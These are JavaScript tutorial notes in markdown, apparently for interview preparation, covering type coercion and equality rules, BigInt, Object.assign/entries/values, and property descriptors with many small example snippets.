Only **6 falsy values** exist in JS.

| Falsy       | Boolean(value) | Notes        |
| ----------- | -------------- | ------------ |
| `false`     | false          | obvious      |
| `0` / `-0`  | false          |              |
| `""`        | false          | empty string |
| `null`      | false          |              |
| `undefined` | false          |              |
| `NaN`       | false          |              |

Everything else is **truthy**, including:

```js
[], {}, "0", "false", new Boolean(false)
```

---

## ⚙️ 8. Operator-Based Coercion

| Operator              | What It Does Internally                                                     |    |               |
| --------------------- | --------------------------------------------------------------------------- | -- | ------------- |
| `+`                   | If either operand is a string → string concatenation, else numeric addition |    |               |
| `-`, `*`, `/`, `%`    | Always → `ToNumber`                                                         |    |               |
| `==`                  | Uses **Abstract Equality Comparison** (special coercion rules)              |    |               |
| `===`                 | No coercion                                                                 |    |               |
| `>` `<`               | → `ToPrimitive` → `ToNumber` (or `ToString` if both strings)                |    |               |
| Logical (`!`, `&&`, ` |                                                                             | `) | → `ToBoolean` |

---

## 🧩 9. The `+` Operator — String vs Number Mode

JS checks the operands **from left to right**:

1. If any operand is a string or becomes string → concatenation
2. Else → numeric addition

### Example:

```js
1 + 2       // 3
"1" + 2     // "12"
1 + "2"     // "12"
1 + 2 + "3" // "33"
"1" + 2 + 3 // "123"
```

---

## 🧠 10. Equality Rules — `==` (Abstract Equality Comparison)

### Simplified Steps:

1. If both same type → compare directly.
2. If one is `null` and other `undefined` → `true`.
3. If one is object and other primitive → `ToPrimitive(object)`.
4. Convert both sides to number, **except if one is string** (converted first).
5. Compare after conversion.

---

### Key Examples

| Expression                | Result  | Reason                  |
| ------------------------- | ------- | ----------------------- |
| `"2" == 2`                | ✅ true  | String → number         |
| `true == 1`               | ✅ true  | Boolean → number        |
| `false == 0`              | ✅ true  | Boolean → number        |
| `"" == 0`                 | ✅ true  | String → number         |
| `null == undefined`       | ✅ true  | Special rule            |
| `null == 0`               | ❌ false | Special case            |
| `[] == ""`                | ✅ true  | [] → "" → 0 both sides  |
| `[] == 0`                 | ✅ true  | [] → "" → 0             |
| `[1] == 1`                | ✅ true  | [1] → "1" → 1           |
| `[1,2] == "1,2"`          | ✅ true  | Array → string          |
| `{}` == "[object Object]" | ✅ true  | {} → string             |
| `NaN == NaN`              | ❌ false | NaN never equals itself |

---

### `===` Strict Equality

No coercion, direct type + value comparison:

```js
0 === false    // false
"2" === 2      // false
null === undefined // false
NaN === NaN    // false
```

---

## ⚙️ 11. Special Case: Objects in Comparisons

When an object is compared with a primitive, the object is first **converted to a primitive** using `ToPrimitive()`.

```js
[1] == 1  // true → [1].toString() → "1" → 1
[1,2] == "1,2" // true
[] == 0  // true → [] → "" → 0
```

---

## 🧩 12. Abstract Equality vs Strict Equality Summary

| Comparison | Type Coercion | Example     | Result |
| ---------- | ------------- | ----------- | ------ |
| `==`       | ✅ Yes         | `"5" == 5`  | true   |
| `===`      | ❌ No          | `"5" === 5` | false  |

---

## ⚡ 13. Edge Cases — Must Memorize

| Expression         | Result | Explanation                  |
| ------------------ | ------ | ---------------------------- |
| `[] == false`      | true   | [] → "" → 0 == 0             |
| `![]`              | false  | [] is truthy                 |
| `[] == ![]`        | true   | [] == false                  |
| `[null] == 0`      | true   | `[null]` → "" → 0            |
| `[undefined] == 0` | true   | same as above                |
| `null == 0`        | false  | special                      |
| `NaN == NaN`       | false  | NaN never equals             |
| `NaN !== NaN`      | true   | always true                  |
| `+[]`              | 0      | [] → "" → 0                  |
| `+{}`              | NaN    | {} → "[object Object]" → NaN |
| `!!"false"`        | true   | Non-empty string is truthy   |

---

## 🧱 14. Relational Comparison (`>`, `<`, `>=`, `<=`)

These convert both sides via `ToPrimitive`, then:

1. If both are strings → lexicographic comparison.
2. Else → numeric comparison.

Examples:

```js
"2" > "10" // true ("2" > "1")
2 > "10"   // false (2 > 10)
```

---

## 🧩 15. Unary Operators & Coercion

| Operator | Conversion                        |
| -------- | --------------------------------- |
| `+x`     | ToNumber                          |
| `-x`     | ToNumber, negated                 |
| `!x`     | ToBoolean, then negated           |
| `~x`     | ToNumber, bitwise NOT             |
| `typeof` | returns string                    |
| `delete` | coerces property names to strings |

Examples:

```js
+"10"  // 10
+true  // 1
+null  // 0
+undefined // NaN
```

---

## ⚙️ 16. Logical Coercion (`&&`, `||`, `??`)

Logical operators **don’t return booleans** — they return one of the operands.

| Operator | Returns                             | Example                           |                         |     |   |                          |
| -------- | ----------------------------------- | --------------------------------- | ----------------------- | --- | - | ------------------------ |
| `a && b` | `a` if falsy, else `b`              | `0 && 5 → 0`, `true && "x" → "x"` |                         |     |   |                          |
| `a       |                                     | b`                                | `a` if truthy, else `b` | `"" |   | "fallback" → "fallback"` |
| `a ?? b` | `a` if not null/undefined, else `b` | `0 ?? 10 → 0`                     |                         |     |   |                          |

---

## 🧠 17. `Symbol.toPrimitive` Hook Recap

Objects can override coercion behavior:

```js
const obj = {
  [Symbol.toPrimitive](hint) {
    if (hint === "number") return 42
    if (hint === "string") return "symbolic"
    return "default"
  }
}
console.log(+obj) // 42
console.log(`${obj}`) // "symbolic"
```

---

## ⚔️ 18. `Object-to-Primitive` Conversion Order Summary

| Hint      | Step 1     | Step 2     |
| --------- | ---------- | ---------- |
| "number"  | valueOf()  | toString() |
| "string"  | toString() | valueOf()  |
| "default" | valueOf()  | toString() |

---

## 🧩 19. Type Conversion Tables (Cheat Sheet)

### ToNumber

| Input       | Result |
| ----------- | ------ |
| `"10"`      | 10     |
| `" 10 "`    | 10     |
| `""`        | 0      |
| `true`      | 1      |
| `false`     | 0      |
| `null`      | 0      |
| `undefined` | NaN    |
| `[]`        | 0      |
| `[1]`       | 1      |
| `[1,2]`     | NaN    |
| `{}`        | NaN    |

### ToString

| Input   | Result            |
| ------- | ----------------- |
| `0`     | "0"               |
| `true`  | "true"            |
| `null`  | "null"            |
| `[1,2]` | "1,2"             |
| `{}`    | "[object Object]" |

### ToBoolean

| Input           | Result |
| --------------- | ------ |
| `0`             | false  |
| `NaN`           | false  |
| `""`            | false  |
| `null`          | false  |
| `undefined`     | false  |
| everything else | true   |

---

## ⚡ 20. Ultimate Coercion Flow (Visual)

```
        ┌────────────┐
        │   value    │
        └─────┬──────┘
              │
     ┌────────┴──────────┐
     │                   │
 Object?           Primitive?
     │                   │
     ▼                   ▼
ToPrimitive()      ToNumber / ToString / ToBoolean
     │
     ▼
Use according to operator context
```

---

## 🧠 21. Rapid Fire (Interview Mode)

1. `null == undefined` → true
2. `null === undefined` → false
3. `[] == 0` → true
4. `[] === 0` → false
5. `[1] + [2,3]` → `"12,3"`
6. `{} + []` → 0 or NaN (depends on parsing)
7. `+[]` → 0
8. `+{}` → NaN
9. `!!"0"` → true
10. `typeof NaN` → "number"
11. `Number(false)` → 0
12. `String(null)` → "null"
13. `Boolean({})` → true
14. `Number([])` → 0
15. `Number([1])` → 1
16. `Number([1,2])` → NaN
17. `+true` → 1
18. `+false` → 0
19. `1 + null` → 1
20. `1 + undefined` → NaN

---

## ⚔️ 22. Common Interview Traps

| Expression      | Result              | Why                                |
| --------------- | ------------------- | ---------------------------------- |
| `[] + {}`       | `"[object Object]"` | [] → "" then concat object string  |
| `{} + []`       | 0                   | Parsed as block + unary +          |
| `[1,2] + [3,4]` | `"1,23,4"`          | Arrays → strings then concatenated |
| `true + false`  | `1`                 | Booleans → numbers                 |
| `"5" - 2`       | `3`                 | "-" triggers ToNumber              |
| `"5" + 2`       | `"52"`              | "+" triggers string mode           |
| `null + 1`      | `1`                 | null → 0                           |
| `undefined + 1` | `NaN`               | undefined → NaN                    |

---

## 🧩 23. Golden Rules of Coercion

1. `"+"` → string first, number second
2. Other arithmetic → number only
3. `==` → applies ToNumber if types differ
4. `===` → no coercion
5. `Object` → ToPrimitive → ToNumber/ToString
6. Only 6 falsy values
7. `NaN` ≠ `NaN`
8. `Symbol` never coerces implicitly (throws)

---

## ⚙️ 24. Best Practices

* Use `===` always unless you know `==` rules.
* Use explicit conversions:

  ```js
  Number(x), String(x), Boolean(x)
  ```
* For truthiness checks:
  `if (!!value)` → ensures Boolean context.
* Never rely on weird coercions like `[] == 0` — that’s code smell.

---

## 🧾 25. Summary Table — Abstract Operations Flow

| Operation     | Input Type | Output    | Used In             |
| ------------- | ---------- | --------- | ------------------- |
| `ToPrimitive` | Object     | Primitive | All conversions     |
| `ToNumber`    | Anything   | Number    | Arithmetic ops      |
| `ToString`    | Anything   | String    | String ops          |
| `ToBoolean`   | Anything   | Boolean   | Logical ops         |
| `ToObject`    | Primitive  | Object    | Wrapper conversions |

---

## ⚡ Final Summary

* JS converts automatically between types using **abstract operations**.
* **Order of coercion** and **operator context** decide outcomes.
* Know `ToPrimitive`, `ToNumber`, and `==` algorithm — you master 90% of coercion.
* Avoid hidden coercion in production; use explicit casting for clarity.
* `==` behaves *magically* — but predictable once you know the spec logic.

---

# **JavaScript: BigInt (Full Deep-Dive, No Nonsense)**

---

## **1. Core Definition**

`BigInt` is a **primitive type** introduced in **ES2020** that allows representation and operations on **arbitrary-precision integers** — values larger (or smaller) than `Number.MAX_SAFE_INTEGER (2^53 - 1)`.

> **Keyword:** Use `n` suffix or `BigInt()` constructor.

```js
123n         // BigInt literal
BigInt(123)  // same result
```

### **Type**

```js
typeof 10n; // "bigint"
```

---

## **2. Why BigInt Exists**

JavaScript’s `Number` type is a **64-bit IEEE 754 float**, giving:

* Integer precision up to **±(2^53 - 1)** = **9,007,199,254,740,991**
* Beyond that → integer math loses accuracy.

```js
Number.MAX_SAFE_INTEGER; // 9007199254740991
9007199254740992 + 1 === 9007199254740993; // false ❌ precision lost
```

BigInt fixes this — it can store **integers of any size**, without rounding.

```js
9007199254740992n + 1n === 9007199254740993n; // true ✅
```

---

## **3. Creating BigInts**

| Syntax           | Example                      | Notes                         |
| ---------------- | ---------------------------- | ----------------------------- |
| **Literal**      | `123n`                       | Add `n` suffix                |
| **Constructor**  | `BigInt(123)`                | Converts numbers or strings   |
| **From string**  | `BigInt("9007199254740995")` | Safe for large values         |
| **From number**  | `BigInt(42)`                 | Fine for integers only        |
| **From boolean** | `BigInt(true)` → `1n`        | Works only for `true`/`false` |

⚠️ Non-integer `Number` → throws:

```js
BigInt(10.5); // RangeError
```

---

## **4. Operations on BigInt**

BigInts support the same arithmetic operators as numbers — but **only with BigInt operands**.

```js
10n + 20n; // 30n
50n - 15n; // 35n
2n * 3n;   // 6n
10n / 3n;  // 3n (integer division)
```

### **Division Rounds Toward Zero**

```js
7n / 2n;   // 3n
-7n / 2n;  // -3n
```

---

## **5. Type Mixing Rules**

BigInt **cannot mix** with `Number` directly — TypeError.

```js
1n + 1; // ❌ TypeError
```

✅ Convert explicitly:

```js
Number(1n) + 1; // 2
BigInt(1) + 1n; // 2n
```

---

## **6. Comparisons**

Comparison operators work between `Number` and `BigInt`, **but equality does not auto-convert types**.

```js
1n < 2;    // true
1n == 1;   // true  (loose equality)
1n === 1;  // false (different types)
```

---

## **7. Unary and Bitwise Operations**

| Operator           | Works? | Notes                               |                       |
| ------------------ | ------ | ----------------------------------- | --------------------- |
| `+x`               | ❌      | TypeError (no unary plus on BigInt) |                       |
| `-x`               | ✅      | Negates BigInt                      |                       |
| `~x`               | ✅      | Bitwise NOT                         |                       |
| `<<`, `>>`, `&`, ` | `, `^` | ✅                                   | Bitwise ops supported |
| `>>>`              | ❌      | Unsigned shift not allowed          |                       |

```js
~5n; // -6n
5n & 3n; // 1n
5n << 2n; // 20n
```

---

## **8. BigInt with Math Functions**

`Math` functions **don’t support BigInt** — they throw.

```js
Math.sqrt(16n); // ❌ TypeError
```

### **Alternative:**

Use manual algorithms or convert:

```js
Number(16n); // 16
```

---

## **9. Conversion Between BigInt and Number**

### **To Number**

```js
Number(123n); // 123
```

⚠️ May lose precision if BigInt > MAX_SAFE_INTEGER.

### **To BigInt**

```js
BigInt(123.0); // 123n
```

⚠️ Fractional numbers throw RangeError.

---

## **10. String Conversion**

```js
(12345n).toString(); // "12345"
(255n).toString(16); // "ff"
BigInt("0x1f"); // 31n
BigInt("0b101"); // 5n
```

---

## **11. Boolean & Truthiness**

All BigInts are truthy except `0n`.

```js
if (0n) console.log("won’t run");
if (10n) console.log("runs");
```

---

## **12. JSON Serialization**

`JSON.stringify()` throws on BigInt.

```js
JSON.stringify({ n: 5n }); // ❌ TypeError
```

### **Fix**

Convert to string manually:

```js
JSON.stringify({ n: 5n.toString() }); // {"n":"5"}
```

or preprocessor:

```js
JSON.stringify(obj, (_, v) => typeof v === "bigint" ? v.toString() : v);
```

---

## **13. Object Wrappers**

Like other primitives, BigInt has an object wrapper.

```js
const x = Object(42n);
typeof x; // "object"
x instanceof BigInt; // true
```

---

## **14. BigInt with Template Literals**

Auto-coerced to string:

```js
`${42n}`; // "42"
```

---

## **15. Performance**

* Slower than `Number` for small integers (since it uses arbitrary precision).
* Scales with number of bits — not constant time.
* But far more accurate for big integer arithmetic.

---

## **16. Use Cases**

| Domain                       | Example                                       |
| ---------------------------- | --------------------------------------------- |
| **Cryptography**             | Modular exponentiation, RSA, hashing          |
| **Blockchain / Web3**        | Token amounts > 64-bit limit                  |
| **High-precision IDs**       | Large database keys or UUID-like IDs          |
| **Mathematical Computation** | Factorials, combinatorics, large integer math |
| **Scientific Computing**     | Arbitrary-precision counting / simulation     |

---

## **17. Edge Cases**

| Case                       | Example      | Output          |
| -------------------------- | ------------ | --------------- |
| Divide by zero             | `1n / 0n`    | `RangeError`    |
| Negative BigInt exponent   | `2n ** -1n`  | ❌ RangeError    |
| BigInt exponentiation      | `2n ** 100n` | Huge integer OK |
| BigInt in `JSON.stringify` | `TypeError`  |                 |
| Unary `+` on BigInt        | `TypeError`  |                 |

---

## **18. BigInt Arithmetic Examples**

### **Factorial**

```js
function factorial(n) {
  let res = 1n;
  for (let i = 2n; i <= n; i++) res *= i;
  return res;
}
factorial(25n);
```

### **Fibonacci**

```js
function fib(n) {
  let a = 0n, b = 1n;
  for (let i = 0n; i < n; i++) [a, b] = [b, a + b];
  return a;
}
fib(1000n); // works for huge n
```

---

## **19. BigInt vs Number — Comparison Table**

| Feature                 | Number                   | BigInt              |
| ----------------------- | ------------------------ | ------------------- |
| Type                    | `number`                 | `bigint`            |
| Range                   | ±(2^53 − 1)              | Virtually unlimited |
| Precision               | 53-bit integer precision | Arbitrary           |
| Fractions               | Yes                      | No                  |
| Memory                  | Fixed 64-bit             | Variable            |
| Performance             | Faster                   | Slower              |
| Safe for large integers | ❌                        | ✅                   |
| Math library support    | ✅                        | ❌                   |
| JSON compatibility      | ✅                        | ❌                   |
| Example                 | `9007199254740992`       | `9007199254740992n` |

---

## **20. BigInt & Typed Arrays**

Typed arrays like `BigInt64Array` and `BigUint64Array` allow binary data handling using BigInts.

```js
const arr = new BigInt64Array(2);
arr[0] = 42n;
arr[1] = -42n;
arr; // [42n, -42n]
```

---

## **21. Rapid-Fire Interview Questions**

### **Basics**

1. What is BigInt in JS?
2. Why can’t JS `Number` handle very large integers?
3. How do you create a BigInt literal?
4. Can you use BigInt with decimal numbers?
5. Is `typeof 1n` equal to `"number"`?

---

### **Intermediate**

6. What happens if you mix BigInt and Number?
7. Why does `JSON.stringify()` fail on BigInt?
8. How is division handled for BigInt?
9. Does BigInt support fractional exponents?
10. What’s the range of BigInt?

---

### **Advanced**

11. Why can’t unary `+` be used on BigInt?
12. What’s the difference between `BigInt()` and `Number()` coercion?
13. How does BigInt behave with bitwise operators?
14. Can BigInt be used as object property keys?
15. When would you *not* use BigInt?

---

## **22. Internal Mechanics**

* BigInt uses **variable-length integer storage** (bignum arithmetic).
* Not IEEE 754 encoded — handled separately in JS engines.
* Operations are exact integer math (no rounding).
* It’s **immutable** — each operation creates a new BigInt.

---

## **23. Polyfill Reality**

Before ES2020 support, libraries like **JSBI** (Google’s polyfill) were used to emulate BigInt with normal Numbers and object wrappers.

```bash
npm install jsbi
```

Then:

```js
const JSBI = require('jsbi');
JSBI.add(JSBI.BigInt(2), JSBI.BigInt(3)); // 5n equivalent
```

---

## **24. Practical Tips**

✅ Use BigInt for:

* IDs, counters, money (integer-based)
* Crypto & blockchain
  ❌ Avoid BigInt for:
* Floating-point math
* Performance-critical numeric loops
* JSON-heavy systems (requires conversion)

---

## **25. One-Line Summary**

> **BigInt = infinite precision integer type** — exact math for big values, integer-only, no decimals, no mixing with Number.


# 🧩 **Object Methods — `Object.assign()`, `Object.entries()`, `Object.values()` (Full Internal Deep Dive)**

These methods are part of ECMAScript’s **Object static API** — utilities that operate on objects directly, not on instances.
They’re crucial for **merging**, **cloning**, and **iterating** over objects safely.

We’ll break down:

* Internal behavior (step-by-step)
* Shallow copy vs deep copy
* Edge cases, performance
* Interview traps and comparisons

---

## 🧠 1. Quick Summary

| Method                              | Returns                       | Mutates?               | Use Case            |
| ----------------------------------- | ----------------------------- | ---------------------- | ------------------- |
| `Object.assign(target, ...sources)` | Target object                 | ✅ Yes (mutates target) | Merge/clone objects |
| `Object.entries(obj)`               | Array of `[key, value]` pairs | ❌ No                   | Iterate or convert  |
| `Object.values(obj)`                | Array of values               | ❌ No                   | Extract values only |
| `Object.keys(obj)` *(related)*      | Array of keys                 | ❌ No                   | Extract keys        |

---

# 🔹 2. `Object.assign()`

---

## ⚙️ 2.1 Definition

`Object.assign(target, ...sources)` copies **own enumerable properties** from one or more source objects into a target object.

### Example:

```js
const target = { a: 1 }
const source = { b: 2, c: 3 }
Object.assign(target, source)

console.log(target) // { a: 1, b: 2, c: 3 }
```

✅ Returns the **same target** (not a new one).

---

## ⚙️ 2.2 Behavior & Rules

* Copies only **own** and **enumerable** properties (not inherited ones).
* Performs **shallow copy** (nested objects/arrays are referenced, not cloned).
* Later sources overwrite earlier ones.
* Target is **mutated**.

---

### Example — Shallow Copy

```js
const obj = { nested: { a: 1 } }
const copy = Object.assign({}, obj)
copy.nested.a = 999

console.log(obj.nested.a) // 999 (same reference)
```

⚠️ `Object.assign` = shallow only.

---

### Example — Multiple Sources

```js
Object.assign({ a: 1 }, { b: 2 }, { c: 3 })
// → { a:1, b:2, c:3 }
```

If keys overlap:

```js
Object.assign({ x: 1 }, { x: 2, y: 3 })
// → { x:2, y:3 }
```

---

### Example — Target Mutation

```js
const target = { x: 1 }
const result = Object.assign(target, { y: 2 })

console.log(target === result) // true
```

---

## ⚙️ 2.3 Use Cases

✅ **Shallow Clone**

```js
const clone = Object.assign({}, obj)
```

✅ **Merge Configs**

```js
const settings = Object.assign({}, defaults, userSettings)
```

✅ **Add Defaults**

```js
Object.assign(target, { status: "active" })
```

---

## ⚙️ 2.4 Copying Symbol Keys

`Object.assign` **includes** symbol keys that are enumerable.

```js
const sym = Symbol("id")
const src = { [sym]: 100 }
const dst = Object.assign({}, src)
console.log(Object.getOwnPropertySymbols(dst)) // [Symbol(id)]
```

---

## ⚔️ 2.5 Pitfalls

### (a) Nested Objects Not Deep Copied

```js
const a = { info: { age: 27 } }
const b = Object.assign({}, a)
b.info.age = 99
console.log(a.info.age) // 99
```

### (b) Target Gets Mutated

```js
const target = { x: 1 }
Object.assign(target, { y: 2 })
console.log(target) // { x:1, y:2 }
```

✅ Safer alternative:

```js
const merged = { ...obj1, ...obj2 }
```

---

# 🔸 3. `Object.entries()`

---

## ⚙️ 3.1 Definition

`Object.entries(obj)` returns an **array of `[key, value]` pairs** for all **own enumerable properties**.

```js
const user = { name: "Arjuna", age: 27 }
console.log(Object.entries(user))
// [["name", "Arjuna"], ["age", 27]]
```

---

## ⚙️ 3.2 Behavior

* Order = property insertion order (ES2015+ stable order)
* Works only for **own enumerable** props
* Keys are always **strings** (even if numeric)

---

### Example — Iteration

```js
for (const [key, value] of Object.entries({ a:1, b:2 })) {
  console.log(key, value)
}
// a 1
// b 2
```

---

### Example — Conversion

Object → Map

```js
const obj = { x: 1, y: 2 }
const map = new Map(Object.entries(obj))
```

Map → Object

```js
const obj2 = Object.fromEntries(map)
```

---

## ⚙️ 3.3 Uses

✅ Convert to array for filtering/sorting:

```js
const obj = { b:2, a:1, c:3 }
const sorted = Object.fromEntries(
  Object.entries(obj).sort(([k1],[k2]) => k1.localeCompare(k2))
)
```

✅ Filter by value:

```js
const data = { a:1, b:2, c:3 }
const filtered = Object.fromEntries(
  Object.entries(data).filter(([_, v]) => v > 1)
)
console.log(filtered) // { b:2, c:3 }
```

---

# 🔹 4. `Object.values()`

---

## ⚙️ 4.1 Definition

`Object.values(obj)` returns an **array of the object’s values**.

```js
const person = { name: "Arjuna", age: 27 }
console.log(Object.values(person)) // ["Arjuna", 27]
```

---

## ⚙️ 4.2 Behavior

* Returns values in key insertion order.
* Ignores non-enumerable and inherited props.

---

### Example — Numeric Keys

Order is ascending for integer-like keys:

```js
const obj = { 100: "a", 2: "b", 7: "c" }
console.log(Object.values(obj)) // ["b","c","a"]
```

---

### Example — Combined with Array Methods

```js
const totals = { x: 10, y: 20, z: 30 }
const sum = Object.values(totals).reduce((a, b) => a + b)
console.log(sum) // 60
```

---

# 🔸 5. Comparison: Keys vs Values vs Entries

| Method                | Returns                             | Example |
| --------------------- | ----------------------------------- | ------- |
| `Object.keys(obj)`    | `["key1","key2"]`                   |         |
| `Object.values(obj)`  | `[value1,value2]`                   |         |
| `Object.entries(obj)` | `[["key1",value1],["key2",value2]]` |         |

Example:

```js
const obj = { a:1, b:2 }
Object.keys(obj)    // ["a","b"]
Object.values(obj)  // [1,2]
Object.entries(obj) // [["a",1],["b",2]]
```

---

# ⚙️ 6. Enumerability & Property Rules

All three (`keys`, `values`, `entries`) only consider:

* **Enumerable** properties
* **Own** properties (not prototype)
* Excludes non-enumerable or symbol keys

```js
const sym = Symbol("id")
const obj = Object.create({ inherited: 1 }, {
  own: { value: 2, enumerable: true },
  hidden: { value: 3, enumerable: false },
  [sym]: { value: 4, enumerable: true }
})
console.log(Object.keys(obj))    // ["own"]
console.log(Object.values(obj))  // [2]
console.log(Object.entries(obj)) // [["own",2]]
```

---

# 🔩 7. Shallow vs Deep — The `assign()` Reality

`Object.assign()` copies values *by reference* for objects and arrays.

```js
const a = { nested: { x: 1 } }
const b = Object.assign({}, a)
b.nested.x = 99
console.log(a.nested.x) // 99 → shared reference
```

✅ Deep copy alternative:

```js
const deep = structuredClone(a)
```

---

# 🧠 8. Real-World Use Cases

### (a) Shallow Clone of Object

```js
const copy = Object.assign({}, obj)
```

### (b) Merging Configs

```js
const config = Object.assign({}, defaults, overrides)
```

### (c) Converting Object → Array

```js
Object.entries(obj).map(([k,v]) => `${k}:${v}`)
```

### (d) Summing Values

```js
const total = Object.values(cart).reduce((a,b)=>a+b,0)
```

### (e) Filtering Objects

```js
const filtered = Object.fromEntries(
  Object.entries(obj).filter(([k,v]) => v !== null)
)
```

---

# ⚔️ 9. Performance Comparison

| Method      | Mutates? | Output           | Use Case         |
| ----------- | -------- | ---------------- | ---------------- |
| `assign()`  | ✅        | Object           | Clone / Merge    |
| `keys()`    | ❌        | Array of strings | Iterate keys     |
| `values()`  | ❌        | Array of values  | Summing / Reduce |
| `entries()` | ❌        | Array of pairs   | Transformations  |

---

# 🧩 10. Common Interview Traps

### (a) `Object.assign()` shallow only

```js
const a = { n: { x: 1 } }
const b = Object.assign({}, a)
b.n.x = 99
console.log(a.n.x) // 99 ❌
```

---

### (b) Non-enumerable ignored

```js
const obj = {}
Object.defineProperty(obj, "x", { value: 1, enumerable: false })
console.log(Object.keys(obj)) // []
```

---

### (c) Prototype properties ignored

```js
const proto = { p: 1 }
const obj = Object.create(proto)
obj.q = 2
console.log(Object.keys(obj)) // ["q"]
```

---

### (d) Numeric key sorting

```js
const obj = { 10: "a", 2: "b" }
Object.keys(obj) // ["2","10"]
```

---

# 🧠 11. Rapid Fire (Interview Mode)

1. Does `Object.assign()` mutate target? → ✅ Yes
2. Is `Object.assign()` deep or shallow copy? → Shallow
3. Does `Object.entries()` include inherited props? → ❌ No
4. Are symbol keys included in `entries()`? → ❌ No
5. Does `Object.values()` preserve order? → ✅ Yes (insertion order)
6. What does `Object.keys()` skip? → Non-enumerable props
7. `Object.assign({}, obj)` equivalent to? → Shallow clone
8. Can `Object.entries()` be reversed with `Object.fromEntries()`? → ✅ Yes
9. Does `Object.assign()` copy getter/setter descriptors? → ❌ No (copies value only)
10. `Object.assign(a,b,c)` merge order? → Rightmost wins.

---

# 🧾 12. Summary Table

| Method            | Input           | Output               | Mutates? | Includes Symbols? | Shallow/Deep | Use            |
| ----------------- | --------------- | -------------------- | -------- | ----------------- | ------------ | -------------- |
| **assign()**      | target, sources | target               | ✅        | ✅ (if enumerable) | Shallow      | Merge / clone  |
| **keys()**        | object          | Array of strings     | ❌        | ❌                 | N/A          | Iterate keys   |
| **values()**      | object          | Array of values      | ❌        | ❌                 | N/A          | Iterate values |
| **entries()**     | object          | Array of [key,value] | ❌        | ❌                 | N/A          | Convert / Map  |
| **fromEntries()** | Array of [k,v]  | Object               | ❌        | ❌                 | N/A          | Rebuild object |

---

# ⚡ Final Takeaway

* `Object.assign()` → **merges or clones**, but **shallow** and **mutates target**.
* `Object.entries()` → **extracts pairs** → great for `map()`, `filter()`, `reduce()`.
* `Object.values()` → **extracts values** → ideal for calculations.
* All skip **non-enumerable** & **prototype** props.
* Combine `entries()` + `fromEntries()` for functional object transformations.

---


# 🔍 **Object Property Descriptors (writable, configurable, enumerable)**

This topic is **fundamental to JavaScript internals** — it defines how every property behaves under the hood.
Let’s go deep — how JS actually stores, locks, and controls object properties.

---

## 🧠 1. What Is a Property Descriptor?

Every property in JS is not just a key–value pair.
It’s an internal record (object) that describes **how** that property behaves.

There are two kinds:

* **Data Descriptor** → `{ value, writable, enumerable, configurable }`
* **Accessor Descriptor** → `{ get, set, enumerable, configurable }`

Both can’t have `value`/`writable` *and* `get`/`set` together — that’s invalid.

---

## ⚙️ 2. The `Object.getOwnPropertyDescriptor()` Method

It lets you see the **descriptor** of a property.

```js
const user = { name: "Arjuna" }
Object.getOwnPropertyDescriptor(user, "name")
```

Output:

```js
{
  value: "Arjuna",
  writable: true,
  enumerable: true,
  configurable: true
}
```

By default, all plain object properties created by literal syntax are **fully writable, enumerable, and configurable.**

---

## 🧩 3. Data Property Descriptors

A **data descriptor** controls:

| Key            | Type    | Default     | Meaning                                       |
| -------------- | ------- | ----------- | --------------------------------------------- |
| `value`        | any     | `undefined` | The actual stored value                       |
| `writable`     | boolean | `true`      | Can you reassign it?                          |
| `enumerable`   | boolean | `true`      | Shows up in loops (`for...in`, `Object.keys`) |
| `configurable` | boolean | `true`      | Can you delete or redefine it later?          |

---

## 🧱 4. Accessor Property Descriptors

If you define getters or setters, descriptor looks like:

```js
const obj = {
  get x() { return 10 },
  set x(v) { console.log(v) }
}
console.log(Object.getOwnPropertyDescriptor(obj, "x"))
```

Output:

```js
{
  get: ƒ x(),
  set: ƒ x(v),
  enumerable: true,
  configurable: true
}
```

Here, no `value` or `writable`.
Instead, data is controlled by getter/setter functions.

---

## ⚔️ 5. `writable` — Controls Reassignment

When `writable: false`, you can’t change the property’s value.

```js
const car = {}
Object.defineProperty(car, "model", {
  value: "Mustang",
  writable: false
})

car.model = "Tesla"
console.log(car.model) // "Mustang"
```

In **strict mode**, trying to reassign will throw a `TypeError`.

---

### 🔬 Note:

`writable: false` doesn’t stop value mutation if the value itself is an object:

```js
const user = {}
Object.defineProperty(user, "info", {
  value: { name: "Arjuna" },
  writable: false
})
user.info.name = "Rawat" // works
```

Because the descriptor locks the **reference**, not the nested object.

---

## 🧱 6. `configurable` — The Most Powerful Flag

This controls whether the property’s **descriptor can be changed** or **deleted**.

If `configurable: false`, you **cannot**:

* Delete the property (`delete obj.key`)
* Redefine the property descriptor
* Switch from data → accessor or vice versa

Example:

```js
const phone = {}
Object.defineProperty(phone, "brand", {
  value: "Apple",
  configurable: false
})
delete phone.brand // ❌ fails
Object.defineProperty(phone, "brand", { value: "Samsung" }) // ❌ TypeError
```

But you can still **change the value** if `writable: true`:

```js
Object.defineProperty(phone, "brand", {
  value: "Apple",
  configurable: false,
  writable: true
})
phone.brand = "Samsung" // ✅ works
```

---

## 🔄 7. When `configurable` is False, `writable` Can Be Changed Only Once

If `configurable: false`, you can still turn `writable: true → false`,
but never the other way around.

```js
const obj = {}
Object.defineProperty(obj, "x", {
  value: 10,
  writable: true,
  configurable: false
})
Object.defineProperty(obj, "x", { writable: false }) // ✅ allowed
Object.defineProperty(obj, "x", { writable: true }) // ❌ TypeError
```

---

## ⚙️ 8. `enumerable` — Visibility in Loops

Controls if a property shows up in loops or `Object.keys()`.

```js
const user = {}
Object.defineProperty(user, "id", {
  value: 1,
  enumerable: false
})

console.log(Object.keys(user)) // []
console.log(user.id) // 1 (still accessible)
```

Common use-case: hide internal or metadata fields.

---

## 🧰 9. `Object.defineProperty()` and `Object.defineProperties()`

You can set or redefine descriptors manually:

```js
const obj = {}
Object.defineProperty(obj, "age", {
  value: 25,
  writable: false,
  enumerable: true,
  configurable: false
})
```

Multiple at once:

```js
Object.defineProperties(obj, {
  name: { value: "Arjuna", writable: true },
  country: { value: "India", enumerable: false }
})
```

---

## 🧩 10. Sealing & Freezing (Descriptor Shortcuts)

These functions modify **all** descriptors:

| Method                          | Effect                                               |
| ------------------------------- | ---------------------------------------------------- |
| `Object.preventExtensions(obj)` | Disallows adding new properties                      |
| `Object.seal(obj)`              | Sets all `configurable: false`                       |
| `Object.freeze(obj)`            | Sets all `configurable: false` and `writable: false` |

Check state:

```js
Object.isExtensible(obj)
Object.isSealed(obj)
Object.isFrozen(obj)
```

---

## 🧠 11. Property Descriptor Inheritance

Only **own** properties have descriptors.
Prototype properties aren’t included by `getOwnPropertyDescriptor`.

```js
const parent = { x: 1 }
const child = Object.create(parent)
Object.getOwnPropertyDescriptor(child, "x") // undefined
```

To inspect the inherited one:

```js
Object.getOwnPropertyDescriptor(Object.getPrototypeOf(child), "x")
```

---

